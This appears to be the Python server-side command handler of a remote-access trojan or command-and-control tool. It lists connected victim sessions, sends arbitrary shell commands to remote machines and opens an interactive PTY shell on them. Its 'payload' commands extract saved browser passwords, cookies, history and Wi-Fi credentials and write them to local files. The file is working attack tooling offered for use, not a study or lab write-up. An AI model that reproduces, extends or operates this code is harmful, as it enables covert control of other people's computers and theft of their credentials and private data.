import json
import os
import pathlib
import select
import socket
import sys
import termios
import threading
import tty
from typing import TYPE_CHECKING, List, Optional

import questionary
from werkzeug.utils import secure_filename

from ..core.logger import log
from ..utils.browser_args import BrowserCommandOptions, parse_browser_command
from ..utils.commands import ALL_COMMAND_GROUPS, CommandID
from ..utils.prompts import checkbox_prompt, confirm_prompt, select_prompt, text_prompt

if TYPE_CHECKING:
    from ..core.server import Server

__all__ = [
    "handle_server_only",
    "handle_client_specific",
    "handle_app_specific",
    "handle_universal",
    "handle_other",
    "print_help",
]

# Prefix → section title mapping (order matters)
_PREFIX_TITLES: dict[str, str] = {
    ":": "Server commands  (prefix :)",
    "@": "App / payload commands  (prefix @)",
    "": "Client / universal commands  (no prefix)",
}


def print_help() -> None:
    """Render the help table dynamically from the command registry."""
    cyan = "\033[1;36m"
    white = "\033[0m"
    dim = "\033[2m"

    # Group commands by their prefix, preserving prefix title order
    groups: dict[str, list[tuple[str, str]]] = {p: [] for p in _PREFIX_TITLES}
    for group in ALL_COMMAND_GROUPS:
        for cmd in group:
            key = cmd.prefix if cmd.prefix in groups else ""
            groups[key].append((cmd.full_usage(), cmd.description))

    # Add the catch-all shell entry under the empty-prefix group
    groups[""].append(("<any shell command>", "Execute directly on the remote client"))

    print()
    for prefix, title in _PREFIX_TITLES.items():
        rows = groups[prefix]
        if not rows:
            continue
        print(f"  {cyan}{title}{white}")
        col_w = max(len(r[0]) for r in rows) + 4
        for usage, desc in rows:
            print(f"    {usage:<{col_w}}{dim}{desc}{white}")


# Handler functions
async def handle_server_only(
    server: "Server",
    command: str,
    client: Optional[socket.socket],
) -> Optional[bool]:
    lc = command.lower()

    if lc == CommandID.HELP:
        print_help()
        return True

    elif lc in (CommandID.CLEAR, CommandID.CLS, CommandID.CLEAN):
        server.terminal_wipe("clean" if lc == CommandID.CLEAN else "clear")
        return True

    elif lc.startswith(CommandID.TARGET_ENDPOINT.split()[0]):  # "target"
        sub = lc.removeprefix("target").strip()
        if sub == "endpoint":
            if not client:
                log("No active session selected.", severity="error")
                return True
            # Find the address of the selected client
            for sid, c in server.clients.items():
                if c["socket"] == client:
                    log(
                        f"    IP   -> {c['address'][0]}\n    PORT -> {c['address'][1]}",
                        severity="info",
                        heading=f"Session [{sid}] Target:",
                    )
            return True

    elif lc == CommandID.SESSIONS:
        server.prune_dead_sessions()
        if not server.clients:
            log("No active clients connected.", severity="warning")
            return True
        print()
        print("  \033[1;36mActive Sessions\033[0m")
        for sid, ctx in server.clients.items():
            state = " [*]" if server.active_session_id == sid else ""
            print(
                f"    [{sid}]{state} {ctx['username']}@{ctx['hostname']} (pwd: {ctx['pwd']})"
            )
        return True

    elif lc.startswith(CommandID.SESSION):
        server.prune_dead_sessions()
        sid = command[len(CommandID.SESSION) + 1 :].strip()
        if not sid:
            if not server.clients:
                log("No active clients connected.", severity="warning")
                return True
            choices = [
                questionary.Choice(
                    title=f"[{sid}] {ctx['username']}@{ctx['hostname']}", value=sid
                )
                for sid, ctx in server.clients.items()
            ]
            sid = await select_prompt("Select session to switch to:", choices)
            if not sid:
                return True

        if sid in server.clients:
            server.active_session_id = sid
            log(f"Switched to session {sid}", severity="success")
        else:
            log(f"Session '{sid}' not found.", severity="error")
        return True

    elif (
        lc == CommandID.CLOSE
        or lc.startswith(CommandID.CLOSE + " ")
        or lc.startswith(CommandID.KILL + " ")
        or lc == CommandID.KILL
    ):
        parts = command.split(" ", 1)
        base_cmd = parts[0].lstrip(":")
        target_sid = parts[1].strip() if len(parts) > 1 else None

        if base_cmd == CommandID.KILL:
            server.prune_dead_sessions()
            if not target_sid:
                if not server.clients:
                    log("No active clients connected.", severity="warning")
                    return True
                choices = [
                    questionary.Choice(
                        title=f"[{sid}] {ctx['username']}@{ctx['hostname']}", value=sid
                    )
                    for sid, ctx in server.clients.items()
                ]
                selected_sids = await checkbox_prompt(
                    "Select sessions to kill:", choices
                )
                if not selected_sids:
                    return True

                if await confirm_prompt(
                    f"Are you sure you want to kill sessions: {', '.join(selected_sids)}?"
                ):
                    for sid in selected_sids:
                        target_sock = server.clients[sid]["socket"]
                        server.send_json(
                            target_sock, {"type": "command", "content": "close_signal"}
                        )
                        server.close(target_sock)
                        del server.clients[sid]
                        if server.active_session_id == sid:
                            server.active_session_id = None
                    log(
                        f"Sessions {', '.join(selected_sids)} terminated.",
                        severity="success",
                    )
                return True

        if target_sid:
            if target_sid not in server.clients:
                log(f"Session '{target_sid}' not found.", severity="error")
                return True
            if not await confirm_prompt(
                f"Are you sure you want to kill session {target_sid}?"
            ):
                return True
            target_sock = server.clients[target_sid]["socket"]
            server.send_json(
                target_sock, {"type": "command", "content": "close_signal"}
            )
            server.close(target_sock)
            del server.clients[target_sid]
            if server.active_session_id == target_sid:
                server.active_session_id = None
            log(f"Session {target_sid} terminated.", severity="success")
            return True
        else:
            # Terminate all
            if not await confirm_prompt(
                "Are you sure you want to close ALL sessions and shutdown the server?"
            ):
                return True
            for sid, ctx in list(server.clients.items()):
                server.send_json(
                    ctx["socket"], {"type": "command", "content": "close_signal"}
                )
            server.shutdown()
            raise SystemExit(0)

    elif lc.startswith(CommandID.ECHO):
        echo_content = command.removeprefix("echo").lstrip()
        if ">>" in echo_content:
            content, path = echo_content.split(">>", 1)
            if path.strip():
                with open(path.strip(), "a") as f:
                    f.write(content.rstrip())
        elif ">" in echo_content:
            content, path = echo_content.split(">", 1)
            if path.strip():
                with open(path.strip(), "w") as f:
                    f.write(content.rstrip())
        else:
            if echo_content:
                print(echo_content)
        return True

    else:
        log(
            "Unknown server command. Type :help for usage.",
            severity="error",
            heading="Not Found",
        )
        return True

    return None


async def handle_client_specific(
    server: "Server",
    client: socket.socket,
    command: str,
) -> Optional[bool]:
    lc = command.lower()

    if lc in (CommandID.PWD, CommandID.CD):
        if not server.send_json(client, {"type": "command", "content": CommandID.PWD}):
            server.drop_session(client)
            return True
        response = server.read_json(client)
        if not response:
            server.drop_session(client)
            return True
        msg = server.print_response(response, show_output=(lc == CommandID.PWD))
        if (
            msg
            and server.active_session_id
            and server.active_session_id in server.clients
        ):
            server.clients[server.active_session_id]["pwd"] = msg.strip()

    elif lc.startswith(CommandID.CD + " "):
        if not server.send_json(client, {"type": "command", "content": command}):
            server.drop_session(client)
            return True
        response = server.read_json(client)
        if not response:
            server.drop_session(client)
            return True
        msg = server.print_response(response, show_output=False)
        if (
            msg
            and server.active_session_id
            and server.active_session_id in server.clients
        ):
            server.clients[server.active_session_id]["pwd"] = msg.strip()

    return None


async def _save_browser_data(
    server: "Server",
    client: socket.socket,
    command: str,
    data_type: str,
    output_path: Optional[str] = None,
) -> Optional[bool]:
    """Internal helper to fetch and save browser data."""
    if not server.send_json(client, {"type": "command", "content": command}):
        server.drop_session(client)
        return True
    response = server.read_json(client)

    if not response:
        server.drop_session(client)
        return True

    content = str(response.get("content", ""))
    status = response.get("status", "success")

    if status == "error":
        log(content, severity="error")
        return True

    # Saving logic
    default_filename = f"browser_{data_type}.json"
    if output_path is not None:
        user_path = output_path.strip()
    else:
        user_path = (
            await text_prompt(
                f"Where do you want to save the {data_type}?", default=default_filename
            )
        ).strip()

    if not user_path:
        return True

    path = pathlib.Path(user_path)
    directory = path.parent
    filename = path.name

    safe_filename = secure_filename(filename)
    if not safe_filename:
        log(f"Invalid output filename: '{user_path}'", severity="error")
        return True

    if directory:
        directory.mkdir(parents=True, exist_ok=True)

    full_path = directory / safe_filename

    if output_path is None and full_path.exists():
        if not await confirm_prompt(
            f"The file {full_path} already exists. Do you want to overwrite?",
            default=False,
        ):
            return True

    with open(full_path, "w", encoding="utf-8") as file:
        try:
            parsed_content = json.loads(content)
            json.dump(parsed_content, file, indent=4)
        except json.JSONDecodeError:
            file.write(content)

    log(f"Data saved to {full_path}", severity="success")
    return True


async def handle_browser_data(
    server: "Server",
    client: socket.socket,
    options: Optional[BrowserCommandOptions] = None,
) -> Optional[bool]:
    """Interactively select what browser data to fetch."""
    choices = [
        questionary.Choice("Fetch Saved Password(s)", value="passwords"),
        questionary.Choice("Fetch Browser History", value="history"),
        questionary.Choice("Fetch Browser Cookies", value="cookies"),
        questionary.Choice("Fetch All (Password, History, and Cookie)", value="all"),
    ]

    selected = await select_prompt("Select browser data to extract:", choices)
    if not selected:
        return True

    # Map selection to client-side sub-commands
    command_map = {
        "passwords": CommandID.GET_PASSWORDS,
        "history": CommandID.GET_HISTORY,
        "cookies": CommandID.GET_COOKIES,
        "all": CommandID.GET_BROWSER_ALL,
    }

    target_cmd = (
        options.to_client_command(override_base=command_map[selected])
        if options
        else str(command_map[selected].value)
    )
    return await _save_browser_data(
        server,
        client,
        target_cmd,
        selected,
        output_path=options.output if options else None,
    )


async def handle_app_specific(
    server: "Server",
    client: socket.socket,
    command: str,
) -> Optional[bool]:
    browser_commands = {
        CommandID.GET_BROWSER_DATA.value: None,
        CommandID.GET_PASSWORDS.value: "passwords",
        CommandID.GET_HISTORY.value: "history",
        CommandID.GET_COOKIES.value: "cookies",
        CommandID.GET_BROWSER_ALL.value: "all",
    }

    cmd_base = command.strip().split(" ", 1)[0]
    if cmd_base in browser_commands:
        try:
            options = parse_browser_command(command)
        except ValueError as e:
            log(f"Invalid command flags: {e}", severity="error")
            return True

        data_type = browser_commands[cmd_base]
        if data_type is None:
            return await handle_browser_data(server, client, options)
        return await _save_browser_data(
            server,
            client,
            options.to_client_command(),
            data_type,
            output_path=options.output,
        )

    if not server.send_json(client, {"type": "command", "content": command}):
        server.drop_session(client)
        return True
    response = server.read_json(client)

    if not response:
        server.drop_session(client)
        return True

    content = str(response.get("content", ""))

    if command in (CommandID.LIST_WIFI,) or command.startswith(CommandID.GET_WIFI):
        sys.stdout.write(content + "\n")

    return None


async def handle_universal(
    server: "Server",
    client: socket.socket,
    command: str,
) -> Optional[bool]:
    server.send_json(client, {"type": "command", "content": command})
    if command.lower() == CommandID.EXIT:
        # Find which session ID this client belongs to
        target_sid = None
        for sid, ctx in list(server.clients.items()):
            if ctx["socket"] == client:
                target_sid = sid
                break

        server.close(client)
        if target_sid:
            del server.clients[target_sid]
            if server.active_session_id == target_sid:
                server.active_session_id = None
            log(f"Session {target_sid} gracefully exited.", severity="info")
        return True
    return None


def handle_pty_session(
    server: "Server",
    client: socket.socket,
    command: str = "",
) -> Optional[bool]:
    """
    PTY passthrough mode.

    Sends the command to the client's persistent PTY, then puts the server
    terminal into raw mode and streams bytes in both directions until the
    user presses Ctrl+] (ASCII 29) to escape back to the command prompt.
    """
    # 1. Send command to client's PTY (append newline so shell executes it)
    cmd_payload = command + "\n" if command else ""
    server.send_json(client, {"type": "pty_cmd", "content": cmd_payload})

    # 2. Forward current terminal size so PTY renders correctly
    try:
        ts = os.get_terminal_size()
        server.send_json(
            client,
            {"type": "pty_resize", "rows": ts.lines, "cols": ts.columns},
        )
    except OSError:
        pass

    # 3. Save current terminal attrs, enter raw mode
    fd = sys.stdin.fileno()
    old_attrs: List[object] = []
    is_tty = os.isatty(fd)
    if is_tty:
        try:
            old_attrs = termios.tcgetattr(fd)  # type: ignore[assignment]
            tty.setraw(fd)
            log(
                "Server terminal set to RAW mode. PTY input streaming started.",
                severity="debug",
            )
        except termios.error as e:
            log(f"Failed to set raw mode: {e}", severity="warning")
    else:
        log(
            "Server stdin is not a TTY. PTY interactivity may be limited.",
            severity="warning",
        )

    stop_event = threading.Event()

    # 4. Thread A: server stdin → pty_input to client
    def _forward_stdin() -> None:
        ESCAPE = b"\x1d"  # Ctrl+]
        while not stop_event.is_set():
            try:
                # Read from raw stdin
                chunk = os.read(fd, 256)
                if not chunk:
                    break
                if chunk == ESCAPE:
                    stop_event.set()
                    server.send_json(client, {"type": "pty_end"})
                    break
                # Forward to client
                server.send_json(
                    client,
                    {"type": "pty_input", "data": chunk.hex()},
                )
            except OSError as e:
                log(f"PTY input stream error: {e}", severity="debug")
                break

    stdin_thread = threading.Thread(
        target=_forward_stdin, daemon=True, name="pty-stdin"
    )
    stdin_thread.start()

    # 5. Main thread: receive pty_output packets, write to stdout
    try:
        while not stop_event.is_set():
            # Use select with a small timeout to avoid blocking read_json
            # and allow checking the stop_event periodically.
            readable, _, _ = select.select([client], [], [], 0.1)
            if not readable:
                continue

            packet = server.read_json(client)
            if not packet:
                stop_event.set()
                server.drop_session(client)
                break

            pkt_type = packet.get("type", "")

            if pkt_type == "pty_output":
                raw_hex = str(packet.get("data", ""))
                try:
                    raw_bytes = bytes.fromhex(raw_hex)
                    sys.stdout.buffer.write(raw_bytes)
                    sys.stdout.buffer.flush()
                except ValueError:
                    pass

            elif pkt_type in ("pty_end", "response"):
                # Client signalled end, or command returned a JSON response
                stop_event.set()
                # If it was a regular response, print it
                if pkt_type == "response":
                    server.print_response(dict(packet))
                break

    finally:
        stop_event.set()
        # 6. Restore terminal attrs
        if old_attrs:
            try:
                termios.tcsetattr(fd, termios.TCSADRAIN, old_attrs)  # type: ignore[arg-type]
            except termios.error:
                pass
        sys.stdout.write("\n")
        sys.stdout.flush()

    return True  # suppress extra newline from caller


def handle_other(
    server: "Server",
    client: socket.socket,
    command: str,
) -> Optional[bool]:
    """Fallback for unknown commands."""
    if not server.send_json(client, {"type": "command", "content": command}):
        server.drop_session(client)
        return True
    response = server.read_json(client)

    if not response:
        server.drop_session(client)
        return True

    server.print_response(response, show_output=True)
    return True
